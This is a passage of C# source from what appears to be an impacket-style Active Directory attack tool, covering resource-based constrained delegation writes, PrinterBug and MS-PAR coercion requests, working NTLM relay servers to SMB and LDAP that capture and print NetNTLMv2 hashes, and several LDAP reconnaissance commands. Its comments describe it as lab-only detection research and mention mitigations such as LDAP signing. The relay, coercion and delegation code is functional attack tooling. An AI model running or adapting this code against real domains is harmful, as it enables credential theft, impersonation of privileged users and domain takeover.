                Console.WriteLine($"{delegateFrom} ({fromSid}) can already act on behalf of {delegateTo}. Not modifying.");
                return 0;
            }

            sd.Dacl.Aces.Add(new NtAce
            {
                AceType = NtAce.AccessAllowed,
                Mask = 983551, // 0xF01FF full control, as rbcd.create_allow_ace
                Sid = LdapSid.FromCanonical(fromSid),
            });
            LdapResult res = ldap.ModifyReplace(dn, RbcdAttr, new[] { sd.GetData() });
            if (res.Success)
            {
                Console.WriteLine($"[+] {delegateFrom} ({fromSid}) can now impersonate users on {delegateTo} via S4U2Proxy.");
                PrintAllowed(ReadSd());
                return 0;
            }

            Console.Error.WriteLine($"[-] Modify failed (result {res.ResultCode}): {res.DiagnosticMessage}");
            return 1;
        }

        if (action is "remove")
        {
            int removed = sd.Dacl.Aces.RemoveAll(a => LdapSid.ToCanonical(a.Sid) == fromSid);
            if (removed == 0)
            {
                Console.WriteLine($"{delegateFrom} ({fromSid}) is not in the list. Nothing to remove.");
                return 0;
            }

            LdapResult res = ldap.ModifyReplace(dn, RbcdAttr, new[] { sd.GetData() });
            Console.WriteLine(res.Success
                ? $"[+] Removed {delegateFrom} ({fromSid}) from the delegation list."
                : $"[-] Modify failed (result {res.ResultCode}): {res.DiagnosticMessage}");
            return res.Success ? 0 : 1;
        }

        Console.Error.WriteLine($"Unknown action '{action}' (use read|write|remove|flush).");
        return 2;
    }

    case "printerbug":
    {
        if (args.Length < 3)
        {
            Console.Error.WriteLine("usage: printerbug <target> <listener-unc>   e.g. printerbug \\\\DC01 \\\\ATTACKER");
            Console.Error.WriteLine("  Builds the MS-RPRN PrinterBug coercion requests (OpenPrinter -> RemoteFindFirstPrinterChangeNotificationEx).");
            return 1;
        }
        string target = args[1];      // print server to coerce, e.g. \\DC01
        string listener = args[2];    // UNC callback the spooler authenticates to, e.g. \\ATTACKER
        Console.WriteLine("=== MS-RPRN PrinterBug (lab / owner-authorised detection research) ===");
        Console.WriteLine($"Coerces TARGET {target} to authenticate OUTBOUND to LISTENER {listener} via \\spoolss.");
        Console.WriteLine("No evasion; request bodies shown for wire study. Lab use only.\n");

        byte[] open = Rprn.BuildOpenPrinter(target);                 // opnum 1, SERVER_READ
        Console.WriteLine($"-- RpcOpenPrinter (opnum {Rprn.OpnumOpenPrinter}) request body --");
        Console.Write(Hex.Dump(open));

        // In a live run the 20-byte PRINTER_HANDLE comes from the OpenPrinter response;
        // a synthetic handle is shown here so the trigger body is inspectable offline.
        byte[] handle = Convert.FromHexString("000102030405060708090a0b0c0d0e0f10111213");
        byte[] trigger = Rprn.BuildRemoteFindFirstPrinterChangeNotificationEx(
            handle, Rprn.PrinterChangeAddJob, listener);            // opnum 65, pOptions=NULL
        Console.WriteLine($"\n-- RpcRemoteFindFirstPrinterChangeNotificationEx (opnum {Rprn.OpnumRemoteFindFirstPrinterChangeNotificationEx}) request body --");
        Console.Write(Hex.Dump(trigger));
        return 0;
    }

    case "par-coerce":
    {
        // MS-PAR (par.py) async-spooler coercion requests — SpoolSample / async-PrinterBug.
        // Offline: builds and hex-dumps the two NDR request bodies. LAB / OWNER-AUTHORISED ONLY.
        if (args.Length < 3)
        {
            Console.Error.WriteLine("usage: par-coerce <target> <listener-unc>   e.g. par-coerce \\\\DC01 \\\\ATTACKER");
            return 1;
        }
        string target = args[1];      // server to coerce, e.g. \\DC01
        string listener = args[2];    // UNC callback the target authenticates to, e.g. \\ATTACKER

        Console.WriteLine("=== MS-PAR async-spooler coercion (lab/owner-authorised detection research) ===");
        Console.WriteLine($"!!! This shape coerces {target} to authenticate to {listener} — LAB ONLY, do not run against un-authorised hosts.");
        Console.WriteLine($"MS-PAR interface {Par.Interface.Uuid} v{Par.Interface.VersionMajor}.{Par.Interface.VersionMinor} (ncacn_ip_tcp via EPM:135, or \\pipe\\spoolss)");
        Console.WriteLine();

        byte[] open = Par.BuildAsyncOpenPrinterRequest(target, listener);
        Console.WriteLine($"-- RpcAsyncOpenPrinter (opnum {Par.OpnumRpcAsyncOpenPrinter}), pPrinterName={target}, client={listener} --");
        Console.WriteLine(Hex.Dump(open));

        // dummy 20-byte handle for the offline dump; the live flow uses the OpenPrinter response handle.
        byte[] demoHandle = new byte[20];
        byte[] trig = Par.BuildRemoteFindFirstPrinterChangeNotificationExRequest(
            demoHandle, Par.PrinterChangeAddJob, listener);
        Console.WriteLine($"-- RemoteFindFirstPrinterChangeNotificationEx (opnum {Par.OpnumRemoteFindFirstPrinterChangeNotificationEx}), pszLocalMachine={listener} --");
        Console.WriteLine(Hex.Dump(trig));
        return 0;
    }

    case "ntlmrelayx":
    {
        // ntlmrelayx.py (SMB->SMB relay core): an SMB2 server that relays a victim's NTLM
        // authentication to a target SMB server. The victim's AUTHENTICATE is computed against the
        // TARGET's challenge (which we relay back), so a successful relay authenticates us to the
        // target as the victim. See impacket examples/ntlmrelayx/servers/smbrelayserver.py.
        //
        // LAB-ONLY. For a self-contained loopback demo, pass victim creds and the example drives a
        // victim against its own listener; the relay forwards to <target-host>. With no victim creds
        // it listens and relays the next real inbound SMB connection (the classic coerced-auth setup).
        if (args.Length < 2)
        {
            Console.Error.WriteLine("usage: ntlmrelayx <target-host> [listen-port=4455] [victim-user victim-pass [domain]]");
            Console.Error.WriteLine("  demo (loopback): ntlmrelayx 127.0.0.1 4455 Administrator 'LabAdm1n!Pass' lab.local");
            Console.Error.WriteLine("  listen only    : ntlmrelayx <target-host> [listen-port]");
            return 2;
        }

        string targetHost = args[1];
        int listenPort = args.Length > 2 ? int.Parse(args[2]) : 4455;
        bool haveVictim = args.Length >= 5;
        string vUser = haveVictim ? args[3] : string.Empty;
        string vPass = haveVictim ? args[4] : string.Empty;
        string vDomain = args.Length > 5 ? args[5] : string.Empty;

        using var server = new Smb2RelayServer(listenPort, System.Net.IPAddress.Loopback);
        server.Start();
        Console.WriteLine($"[*] ntlmrelayx (SMB->SMB) listening on 127.0.0.1:{server.Port}, relaying to {targetHost}");

        // Open the relay connection to the real target up front (NEGOTIATE done here).
        using var target = new Smb2RelayClientTarget(targetHost);

        // Optional loopback victim: authenticate against our own listener in the background.
        System.Threading.Tasks.Task? victimTask = null;
        if (haveVictim)
        {
            Console.WriteLine($"[*] (demo) driving a victim '{vUser}' against the listener");
            victimTask = System.Threading.Tasks.Task.Run(() =>
            {
                using var victim = new Smb2Client();
                victim.Connect("127.0.0.1", listenPort);
                victim.Negotiate();
                victim.Login(vDomain, vUser, vPass);
            });
        }
        else
        {
            Console.WriteLine("[*] waiting for an inbound SMB connection to relay...");
        }

        Smb2RelayOutcome outcome = server.AcceptAndRelay(target);

        Console.WriteLine($"[*] victim {outcome.VictimEndpoint} relayed to {targetHost}");
        Console.WriteLine($"    relayed challenge (target's): {Convert.ToHexString(outcome.RelayedChallenge).ToLowerInvariant()}");

        // Harvest the NetNTLMv2 hash from the victim's AUTHENTICATE + the (relayed) server challenge —
        // the same crackable material impacket's SMB server logs for every capture.
        try
        {
            byte[] serverChallenge = NtlmChallenge.Parse(outcome.RelayedChallenge).ServerChallenge;
            NtlmAuthenticate victimAuth = NtlmAuthenticate.Parse(outcome.VictimAuthenticate);
            Console.WriteLine($"[+] Captured NetNTLMv2 hash:");
            Console.WriteLine($"    {NetNtlmv2.Format(serverChallenge, victimAuth)}");
        }
        catch (Exception ex)
        {
            Console.Error.WriteLine($"    (could not format captured hash: {ex.Message})");
        }

        if (outcome.Relayed)
        {
            Console.WriteLine($"[+] Relay SUCCEEDED: authenticated to {targetHost} as the victim (target session 0x{target.Client.SessionId:X}).");
        }
        else
        {
            Console.WriteLine($"[-] Relay failed: target returned {NtStatus.Describe(outcome.TargetStatus)} (0x{outcome.TargetStatus:X8}).");
        }

        try { victimTask?.Wait(5000); } catch { /* victim may error after relay completes; not fatal */ }
        return outcome.Relayed ? 0 : 1;
    }

    case "ntlmrelayx-http":
    {
        // ntlmrelayx.py HTTP relay server: an HTTP endpoint that coerces NTLM (WWW-Authenticate: NTLM)
        // and relays the victim's authentication to a target SMB server. The common coerced-auth
        // vector (PetitPotam/PrinterBug over HTTP/WebDAV). See
        // examples/ntlmrelayx/servers/httprelayserver.py. LAB-ONLY; loopback demo as with the SMB relay.
        if (args.Length < 2)
        {
            Console.Error.WriteLine("usage: ntlmrelayx-http <target-host> [listen-port=8080] [victim-user victim-pass [domain]]");
            Console.Error.WriteLine("  demo (loopback): ntlmrelayx-http 127.0.0.1 8080 Administrator 'LabAdm1n!Pass' lab.local");
            return 2;
        }

        string targetHost = args[1];
        int listenPort = args.Length > 2 ? int.Parse(args[2]) : 8080;
        bool haveVictim = args.Length >= 5;
        string vUser = haveVictim ? args[3] : string.Empty;
        string vPass = haveVictim ? args[4] : string.Empty;
        string vDomain = args.Length > 5 ? args[5] : string.Empty;

        using var httpServer = new HttpRelayServer(listenPort, System.Net.IPAddress.Loopback);
        httpServer.Start();
        Console.WriteLine($"[*] ntlmrelayx (HTTP->SMB) listening on http://127.0.0.1:{httpServer.Port}/, relaying to {targetHost}");
        using var httpTarget = new Smb2RelayClientTarget(targetHost);

        System.Threading.Tasks.Task? victimTask = null;
        if (haveVictim)
        {
            Console.WriteLine($"[*] (demo) driving an HTTP victim '{vUser}' against the listener");
            victimTask = System.Threading.Tasks.Task.Run(() => HttpNtlmVictim("127.0.0.1", listenPort, vDomain, vUser, vPass));
        }
        else
        {
            Console.WriteLine("[*] waiting for an inbound HTTP connection to relay...");
        }

        HttpRelayOutcome result = httpServer.AcceptAndRelay(httpTarget);
        Console.WriteLine($"[*] victim {result.VictimEndpoint} ({result.RequestLine}) relayed to {targetHost}");
        Console.WriteLine($"    relayed challenge (target's): {Convert.ToHexString(result.RelayedChallenge).ToLowerInvariant()}");
        try
        {
            byte[] serverChallenge = NtlmChallenge.Parse(result.RelayedChallenge).ServerChallenge;
            NtlmAuthenticate victimAuth = NtlmAuthenticate.Parse(result.VictimAuthenticate);
            Console.WriteLine("[+] Captured NetNTLMv2 hash:");
            Console.WriteLine($"    {NetNtlmv2.Format(serverChallenge, victimAuth)}");
        }
        catch (Exception ex)
        {
            Console.Error.WriteLine($"    (could not format captured hash: {ex.Message})");
        }

        Console.WriteLine(result.Relayed
            ? $"[+] Relay SUCCEEDED: authenticated to {targetHost} as the victim (target session 0x{httpTarget.Client.SessionId:X})."
            : $"[-] Relay failed: target returned {NtStatus.Describe(result.TargetStatus)} (0x{result.TargetStatus:X8}).");

        try { victimTask?.Wait(5000); } catch { /* victim may error after relay completes; not fatal */ }
        return result.Relayed ? 0 : 1;
    }

    case "ntlmrelayx-ldap":
    {
        // ntlmrelayx.py ldapattack: relay a victim's NTLM to the DC's LDAP, bind as the victim, then
        // act over that authenticated channel (here: a whoami-style search; the rbcd/dacledit/
        // addcomputer write primitives can run on the same bound connection). See
        // examples/ntlmrelayx/attacks/ldapattack.py. LAB-ONLY; loopback demo.
        //
        // Note: a DC that enforces LDAP signing / channel binding rejects the unsigned relayed bind.
        // That rejection is the intended mitigation and a faithful outcome to capture.
        if (args.Length < 6)
        {
            Console.Error.WriteLine("usage: ntlmrelayx-ldap <dc-host> <listen-port> <victim-user> <victim-pass> <domain-fqdn>");
            Console.Error.WriteLine("  demo (loopback): ntlmrelayx-ldap 127.0.0.1 4457 Administrator 'LabAdm1n!Pass' lab.local");
            return 2;
        }

        string dcHost = args[1];
        int listenPort = int.Parse(args[2]);
        string vUser = args[3];
        string vPass = args[4];
        string domainFqdn = args[5];
        string netbios = domainFqdn.Split('.')[0].ToUpperInvariant();
        string baseDn = "dc=" + domainFqdn.Replace(".", ",dc=");

        using var relayServer = new Smb2RelayServer(listenPort, System.Net.IPAddress.Loopback);
        relayServer.Start();
        Console.WriteLine($"[*] ntlmrelayx (SMB->LDAP) listening on 127.0.0.1:{relayServer.Port}, relaying to ldap://{dcHost}");
        using var ldapTarget = new LdapRelayClientTarget(dcHost);

        Console.WriteLine($"[*] (demo) driving a victim '{vUser}' against the listener");
        var victimTask = System.Threading.Tasks.Task.Run(() =>
        {
            using var victim = new Smb2Client();
            victim.Connect("127.0.0.1", listenPort);
            victim.Negotiate();
            victim.Login(netbios, vUser, vPass);
        });

        Smb2RelayOutcome outcome;
        try
        {
            outcome = relayServer.AcceptAndRelay(ldapTarget);
        }
        catch (Exception ex)
        {
            Console.Error.WriteLine($"[-] Relay to LDAP failed during the bind: {ex.Message}");
            Console.Error.WriteLine("    (A DC enforcing LDAP signing / channel binding rejects an unsigned relayed bind — the mitigation.)");
            try { victimTask.Wait(3000); } catch { }
            return 1;
        }

        Console.WriteLine($"[*] victim {outcome.VictimEndpoint} relayed to ldap://{dcHost}");
        try
        {
            byte[] serverChallenge = NtlmChallenge.Parse(outcome.RelayedChallenge).ServerChallenge;
            NtlmAuthenticate victimAuth = NtlmAuthenticate.Parse(outcome.VictimAuthenticate);
            Console.WriteLine($"[+] Captured NetNTLMv2 hash:\n    {NetNtlmv2.Format(serverChallenge, victimAuth)}");
        }
        catch { /* best-effort */ }

        if (!outcome.Relayed)
        {
            Console.Error.WriteLine($"[-] Relayed LDAP bind rejected (LDAP result {outcome.TargetStatus}).");
            Console.Error.WriteLine("    This is the LDAP-signing / channel-binding mitigation working as intended.");
            try { victimTask.Wait(3000); } catch { }
            return 1;
        }

        Console.WriteLine($"[+] Relayed LDAP bind SUCCEEDED: the DC authenticated the bind as the victim (LDAP result 0).");
        // Post-relay action: a whoami-style search over the authenticated channel (writes could follow).
        try
        {
            IReadOnlyList<SearchEntry> es = ldapTarget.Ldap.Search(baseDn,
                LdapFilter.AllOf(LdapFilter.PresentOf("objectClass"), LdapFilter.Equal("sAMAccountName", vUser)),
                new[] { "distinguishedName", "objectSid" });
            if (es.Count > 0)
            {
                Console.WriteLine($"    whoami (as relayed victim): {es[0].Get("distinguishedName")}");
                Console.WriteLine("    [i] rbcd / dacledit / addcomputer write primitives can now run over this bound connection.");
            }
        }
        catch (Exception ex) when (ex is IOException or System.Net.Sockets.SocketException)
        {
            // The relayed NTLM bind negotiated signing/sealing; a DC that enforces LDAP integrity
            // resets unsigned post-bind operations (the relay holds no session key to seal them).
            Console.WriteLine("    [!] The DC accepted the bind but reset the follow-on (unsigned) LDAP operation.");
            Console.WriteLine("        This is LDAP signing / sealing enforcement — the mitigation: the relay can");
            Console.WriteLine("        authenticate the bind but cannot issue sealed operations without the session key.");
        }

        try { victimTask.Wait(5000); } catch { }
        return 0;
    }

    case "ldap-whoami":
    {
        // RFC 4532 LDAP "Who am I?" extended op: the authzId the DC resolved this bind to (e.g.
        // u:LAB\Administrator). The LDAP analogue of rpc-whoami; confirms the bound identity.
        const string lwUsage = "usage: ldap-whoami <domain-fqdn/user[:password]@host> [port]   (e.g. lab.local/Administrator:'LabAdm1n!Pass'@127.0.0.1)";
        Creds _c = Creds.ResolveOrExit(args, 1, lwUsage);
        string host = _c.Host, password = _c.PasswordOrEmpty, domainFqdn = _c.DomainOrEmpty;
        if (string.IsNullOrEmpty(domainFqdn)) { Console.Error.WriteLine(lwUsage); return 2; }
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 389;
        string bindName = _c.User.Contains('@') ? _c.User : $"{_c.User}@{domainFqdn}";

        using LdapConnection ldap = LdapAuth.ConnectAndBind(host, port, bindName, password, domainFqdn, out LdapBindResponse bind);
        if (!bind.Success)
        {
            Console.Error.WriteLine($"Bind failed (result {bind.ResultCode}): {bind.DiagnosticMessage}");
            return 1;
        }

        string authzId = ldap.WhoAmI();
        Console.WriteLine($"{host} resolved this bind to: {(string.IsNullOrEmpty(authzId) ? "(anonymous / none)" : authzId)}");
        return 0;
    }

    case "ldap-rootdse":
    {
        // The RootDSE (base "", scope base) — the first LDAP recon step: naming contexts, DNS host
        // name, functional levels, supported controls/SASL mechanisms. Operational attributes are not
        // returned by "*", so they are requested explicitly. Read-only; no divergence.
        const string rdUsage = "usage: ldap-rootdse <domain-fqdn/user[:password]@host> [port]";
        Creds _c = Creds.ResolveOrExit(args, 1, rdUsage);
        string host = _c.Host, password = _c.PasswordOrEmpty, domainFqdn = _c.DomainOrEmpty;
        if (string.IsNullOrEmpty(domainFqdn)) { Console.Error.WriteLine(rdUsage); return 2; }
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 389;
        string bindName = _c.User.Contains('@') ? _c.User : $"{_c.User}@{domainFqdn}";

        using LdapConnection ldap = LdapAuth.ConnectAndBind(host, port, bindName, password, domainFqdn, out LdapBindResponse bind);
        if (!bind.Success)
        {
            Console.Error.WriteLine($"Bind failed (result {bind.ResultCode}): {bind.DiagnosticMessage}");
            return 1;
        }

        string[] attrs =
        {
            "*", "supportedLDAPVersion", "supportedControl", "supportedSASLMechanisms",
            "supportedCapabilities", "namingContexts", "defaultNamingContext", "rootDomainNamingContext",
            "configurationNamingContext", "schemaNamingContext", "dnsHostName", "serverName",
            "ldapServiceName", "domainFunctionality", "forestFunctionality", "domainControllerFunctionality",
            "currentTime", "highestCommittedUSN", "isGlobalCatalogReady",
        };
        IReadOnlyList<SearchEntry> entries = ldap.Search(
            string.Empty, LdapFilter.PresentOf("objectClass"), attrs, scope: LdapSearchScope.BaseObject);

        Console.WriteLine($"RootDSE of {host}:");
        foreach (SearchEntry e in entries)
        {
            foreach (SearchAttribute a in e.Attributes)
            {
                foreach (byte[] v in a.Values)
                {
                    Console.WriteLine($"  {a.Type}: {System.Text.Encoding.UTF8.GetString(v)}");
                }
            }
        }

        return 0;
    }

    case "get-adcomputers":
    {
        // GetADComputers.py: LDAP-search a DC for all computer objects and print
        // sAMAccountName / dNSHostName / operatingSystem / operatingSystemVersion.
        // Binds simple (lab path; see docs) and searches (&(objectCategory=computer)(objectClass=computer)).
        const string gacUsage = "usage: get-adcomputers <domain-fqdn/user[:password]@host> [port]   (e.g. lab.local/Administrator:'LabAdm1n!Pass'@127.0.0.1)";
        Creds _c = Creds.ResolveOrExit(args, 1, gacUsage);
        string host = _c.Host, password = _c.PasswordOrEmpty, domainFqdn = _c.DomainOrEmpty;
        if (string.IsNullOrEmpty(domainFqdn)) { Console.Error.WriteLine(gacUsage); return 2; }
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 389;

        string baseDn = "dc=" + domainFqdn.Replace(".", ",dc=");
        string bindName = _c.User.Contains('@') ? _c.User : $"{_c.User}@{domainFqdn}";

        using LdapConnection ldap = LdapAuth.ConnectAndBind(host, port, bindName, password, domainFqdn, out LdapBindResponse bind);
        if (!bind.Success)
        {
            Console.Error.WriteLine($"Bind failed (result {bind.ResultCode}): {bind.DiagnosticMessage}");
            return 1;
        }

        baseDn = ldap.DefaultNamingContext ?? baseDn;

        LdapFilter filter = LdapFilter.AllOf(
            LdapFilter.Equal("objectCategory", "computer"),
            LdapFilter.Equal("objectClass", "computer"));
        string[] attrs = { "sAMAccountName", "dNSHostName", "operatingSystem", "operatingSystemVersion" };
        IReadOnlyList<SearchEntry> entries = ldap.Search(baseDn, filter, attrs, pageSize: 1000);

        Console.WriteLine($"Querying {host} ({baseDn}) for computer objects (GetADComputers.py)");
        Console.WriteLine();
        Console.WriteLine($"{"SAM AcctName",-20} {"DNS Hostname",-28} {"OS Version",-14} OS");
        Console.WriteLine($"{new string('-', 20)} {new string('-', 28)} {new string('-', 14)} {new string('-', 20)}");
        foreach (SearchEntry e in entries)
        {
            Console.WriteLine($"{e.Get("sAMAccountName"),-20} {e.Get("dNSHostName"),-28} " +
                $"{e.Get("operatingSystemVersion"),-14} {e.Get("operatingSystem")}");
        }

        Console.WriteLine();
        Console.WriteLine($"{entries.Count} computer object(s).");
        return 0;
    }

    case "get-addomain":
    {
        // Read the domain NC root object over LDAP: domain policy (min password length, lockout
        // threshold, password age), ms-DS-MachineAccountQuota, and functional levels. The LDAP view
        // of the domain's posture. Read-only recon; no divergence.
        const string gdUsage = "usage: get-addomain <domain-fqdn/user[:password]@host> [port]   (e.g. lab.local/Administrator:'LabAdm1n!Pass'@127.0.0.1)";
        Creds _c = Creds.ResolveOrExit(args, 1, gdUsage);
        string host = _c.Host, password = _c.PasswordOrEmpty, domainFqdn = _c.DomainOrEmpty;
        if (string.IsNullOrEmpty(domainFqdn)) { Console.Error.WriteLine(gdUsage); return 2; }
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 389;

        string baseDn = "dc=" + domainFqdn.Replace(".", ",dc=");
        string bindName = _c.User.Contains('@') ? _c.User : $"{_c.User}@{domainFqdn}";

        using LdapConnection ldap = LdapAuth.ConnectAndBind(host, port, bindName, password, domainFqdn, out LdapBindResponse bind);
        if (!bind.Success)
        {
            Console.Error.WriteLine($"Bind failed (result {bind.ResultCode}): {bind.DiagnosticMessage}");
            return 1;
        }

        baseDn = ldap.DefaultNamingContext ?? baseDn;

        string[] attrs =
        {
            "objectSid", "ms-DS-MachineAccountQuota", "minPwdLength", "pwdHistoryLength",
            "lockoutThreshold", "maxPwdAge", "minPwdAge", "pwdProperties",
            "msDS-Behavior-Version", "whenCreated",
        };
        IReadOnlyList<SearchEntry> entries = ldap.Search(
            baseDn, LdapFilter.PresentOf("objectClass"), attrs, scope: LdapSearchScope.BaseObject);

        static string RelTimeDays(string raw)
        {
            if (!long.TryParse(raw, out long t) || t == 0) return "(unset)";
            double days = -t / (1e7 * 60 * 60 * 24);
            return days >= 10000 ? "(never)" : $"{days:0.##} days";
        }

        Console.WriteLine($"Domain object {baseDn} on {host}:");
        foreach (SearchEntry e in entries)
        {
            byte[]? sid = e.GetRaw("objectSid");
            if (sid is not null) Console.WriteLine($"  Domain SID             : {LdapSid.ToCanonical(sid)}");
            Console.WriteLine($"  MachineAccountQuota    : {e.Get("ms-DS-MachineAccountQuota")}");
            Console.WriteLine($"  Min password length    : {e.Get("minPwdLength")}");
            Console.WriteLine($"  Password history       : {e.Get("pwdHistoryLength")}");
            Console.WriteLine($"  Lockout threshold      : {e.Get("lockoutThreshold")}");
            Console.WriteLine($"  Max password age       : {RelTimeDays(e.Get("maxPwdAge"))}");
            Console.WriteLine($"  Min password age       : {RelTimeDays(e.Get("minPwdAge"))}");
            Console.WriteLine($"  Password properties    : 0x{(int.TryParse(e.Get("pwdProperties"), out int pp) ? pp : 0):x8}");
            Console.WriteLine($"  Domain functional level: {e.Get("msDS-Behavior-Version")}");
            Console.WriteLine($"  Created                : {e.Get("whenCreated")}");
        }
        return 0;
    }

    case "get-gpos":
    {
        // LDAP-search a DC for Group Policy objects (groupPolicyContainer): display name, the
        // SYSVOL path, and version. Read-only recon; no divergence.
        const string gpUsage = "usage: get-gpos <domain-fqdn/user[:password]@host> [port]   (e.g. lab.local/Administrator:'LabAdm1n!Pass'@127.0.0.1)";
        Creds _c = Creds.ResolveOrExit(args, 1, gpUsage);
        string host = _c.Host, password = _c.PasswordOrEmpty, domainFqdn = _c.DomainOrEmpty;
        if (string.IsNullOrEmpty(domainFqdn)) { Console.Error.WriteLine(gpUsage); return 2; }
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 389;

        string baseDn = "dc=" + domainFqdn.Replace(".", ",dc=");
        string bindName = _c.User.Contains('@') ? _c.User : $"{_c.User}@{domainFqdn}";

        using LdapConnection ldap = LdapAuth.ConnectAndBind(host, port, bindName, password, domainFqdn, out LdapBindResponse bind);
        if (!bind.Success)
        {
            Console.Error.WriteLine($"Bind failed (result {bind.ResultCode}): {bind.DiagnosticMessage}");
            return 1;
        }

        baseDn = ldap.DefaultNamingContext ?? baseDn;

        LdapFilter filter = LdapFilter.Equal("objectClass", "groupPolicyContainer");
        string[] attrs = { "displayName", "cn", "gPCFileSysPath", "versionNumber", "flags" };
        IReadOnlyList<SearchEntry> entries = ldap.Search(baseDn, filter, attrs, pageSize: 1000);

        Console.WriteLine($"Querying {host} ({baseDn}) for Group Policy objects");
        Console.WriteLine();
        foreach (SearchEntry e in entries)
        {
            Console.WriteLine($"{e.Get("displayName")}  {e.Get("cn")}");
            Console.WriteLine($"    path    : {e.Get("gPCFileSysPath")}");
            Console.WriteLine($"    version : {e.Get("versionNumber")}   flags: {e.Get("flags")}");
        }

        Console.WriteLine();
        Console.WriteLine($"{entries.Count} GPO(s).");
        return 0;
    }

    case "get-adous":
    {
        // LDAP-search a DC for organizationalUnit objects — the directory's OU tree (structure recon,
        // and the target-OU input for dacledit / badsuccessor). Read-only recon; no divergence.
        const string goUsage = "usage: get-adous <domain-fqdn/user[:password]@host> [port]   (e.g. lab.local/Administrator:'LabAdm1n!Pass'@127.0.0.1)";
        Creds _c = Creds.ResolveOrExit(args, 1, goUsage);
        string host = _c.Host, password = _c.PasswordOrEmpty, domainFqdn = _c.DomainOrEmpty;
        if (string.IsNullOrEmpty(domainFqdn)) { Console.Error.WriteLine(goUsage); return 2; }
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 389;

        string baseDn = "dc=" + domainFqdn.Replace(".", ",dc=");
        string bindName = _c.User.Contains('@') ? _c.User : $"{_c.User}@{domainFqdn}";

        using LdapConnection ldap = LdapAuth.ConnectAndBind(host, port, bindName, password, domainFqdn, out LdapBindResponse bind);
        if (!bind.Success)
        {
            Console.Error.WriteLine($"Bind failed (result {bind.ResultCode}): {bind.DiagnosticMessage}");
            return 1;
        }

        baseDn = ldap.DefaultNamingContext ?? baseDn;

        LdapFilter filter = LdapFilter.Equal("objectClass", "organizationalUnit");
        string[] attrs = { "ou", "distinguishedName", "description", "gPLink" };
        IReadOnlyList<SearchEntry> entries = ldap.Search(baseDn, filter, attrs, pageSize: 1000);

        Console.WriteLine($"Querying {host} ({baseDn}) for organizationalUnit objects");
        Console.WriteLine();
        foreach (SearchEntry e in entries)
        {
            Console.WriteLine(e.Get("distinguishedName") is { Length: > 0 } dn ? dn : e.ObjectName);
            string desc = e.Get("description");
            if (!string.IsNullOrEmpty(desc)) Console.WriteLine($"    description: {desc}");
            if (!string.IsNullOrEmpty(e.Get("gPLink"))) Console.WriteLine($"    (has linked GPO)");
        }

        Console.WriteLine();
        Console.WriteLine($"{entries.Count} organizationalUnit object(s).");
        return 0;
    }

    case "get-adprivusers":
    {
        // LDAP-search a DC for adminCount=1 objects — the accounts and groups under AdminSDHolder /
        // SDProp protection (the domain's privileged principals). Standard privilege-recon query.
        // Read-only recon; no divergence.
        const string gpUsage = "usage: get-adprivusers <domain-fqdn/user[:password]@host> [port]   (e.g. lab.local/Administrator:'LabAdm1n!Pass'@127.0.0.1)";
        Creds _c = Creds.ResolveOrExit(args, 1, gpUsage);
        string host = _c.Host, password = _c.PasswordOrEmpty, domainFqdn = _c.DomainOrEmpty;
        if (string.IsNullOrEmpty(domainFqdn)) { Console.Error.WriteLine(gpUsage); return 2; }
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 389;

        string baseDn = "dc=" + domainFqdn.Replace(".", ",dc=");
        string bindName = _c.User.Contains('@') ? _c.User : $"{_c.User}@{domainFqdn}";

        using LdapConnection ldap = LdapAuth.ConnectAndBind(host, port, bindName, password, domainFqdn, out LdapBindResponse bind);
        if (!bind.Success)
        {
            Console.Error.WriteLine($"Bind failed (result {bind.ResultCode}): {bind.DiagnosticMessage}");
            return 1;
        }

        baseDn = ldap.DefaultNamingContext ?? baseDn;

        LdapFilter filter = LdapFilter.Equal("adminCount", "1");
        string[] attrs = { "sAMAccountName", "distinguishedName", "objectClass", "adminCount" };
        IReadOnlyList<SearchEntry> entries = ldap.Search(baseDn, filter, attrs, pageSize: 1000);

        Console.WriteLine($"Querying {host} ({baseDn}) for adminCount=1 (AdminSDHolder-protected) principals");
        Console.WriteLine();
        foreach (SearchEntry e in entries)
        {
            // objectClass is multi-valued; the most-derived (user / group / computer) is the last.
            string kind = "object";
            SearchAttribute? oc = e.Attributes.FirstOrDefault(a => string.Equals(a.Type, "objectClass", StringComparison.OrdinalIgnoreCase));
            if (oc is { Values.Count: > 0 })
            {
                string leaf = System.Text.Encoding.UTF8.GetString(oc.Values[^1]);
                kind = leaf;
            }
            string sam = e.Get("sAMAccountName");
            Console.WriteLine($"  [{kind,-8}] {(string.IsNullOrEmpty(sam) ? e.ObjectName : sam)}");
            if (!string.IsNullOrEmpty(sam)) Console.WriteLine($"             {e.Get("distinguishedName")}");
        }

        Console.WriteLine();
        Console.WriteLine($"{entries.Count} protected principal(s).");
        return 0;
    }

    case "ldap-query":
    {
        // Generic LDAP search: an arbitrary RFC 4515 filter + optional attribute list, over the
        // default NtlmBind path. The SOC's ldapsearch equivalent for ad-hoc directory recon.
        const string lqUsage = "usage: ldap-query <domain-fqdn/user[:password]@host> <filter> [attrs-csv] [base-dn] [port]\n" +
                               "  e.g. ldap-query lab.local/Administrator:'LabAdm1n!Pass'@127.0.0.1 '(&(objectClass=user)(userAccountControl=512))' sAMAccountName,userPrincipalName";
        Creds _c = Creds.ResolveOrExit(args, 1, lqUsage);
        string host = _c.Host, password = _c.PasswordOrEmpty, domainFqdn = _c.DomainOrEmpty;
        if (string.IsNullOrEmpty(domainFqdn)) { Console.Error.WriteLine(lqUsage); return 2; }

        int ai = _c.NextIndex;
        if (args.Length <= ai) { Console.Error.WriteLine(lqUsage); return 2; }
        string filterText = args[ai++];
        string[] attrs = args.Length > ai && args[ai].Length > 0 && args[ai] != "-"
            ? args[ai++].Split(',', StringSplitOptions.RemoveEmptyEntries | StringSplitOptions.TrimEntries)
            : Array.Empty<string>();
        string defaultBase = "dc=" + domainFqdn.Replace(".", ",dc=");
        bool explicitBase = args.Length > ai && args[ai].Contains('=');
        string baseDn = explicitBase ? args[ai++] : defaultBase;
        int port = args.Length > ai ? int.Parse(args[ai]) : 389;

        LdapFilter filter;
        try
        {
            filter = LdapFilterParser.Parse(filterText);
        }
        catch (FormatException ex)
        {
            Console.Error.WriteLine($"Bad filter: {ex.Message}");
            return 2;
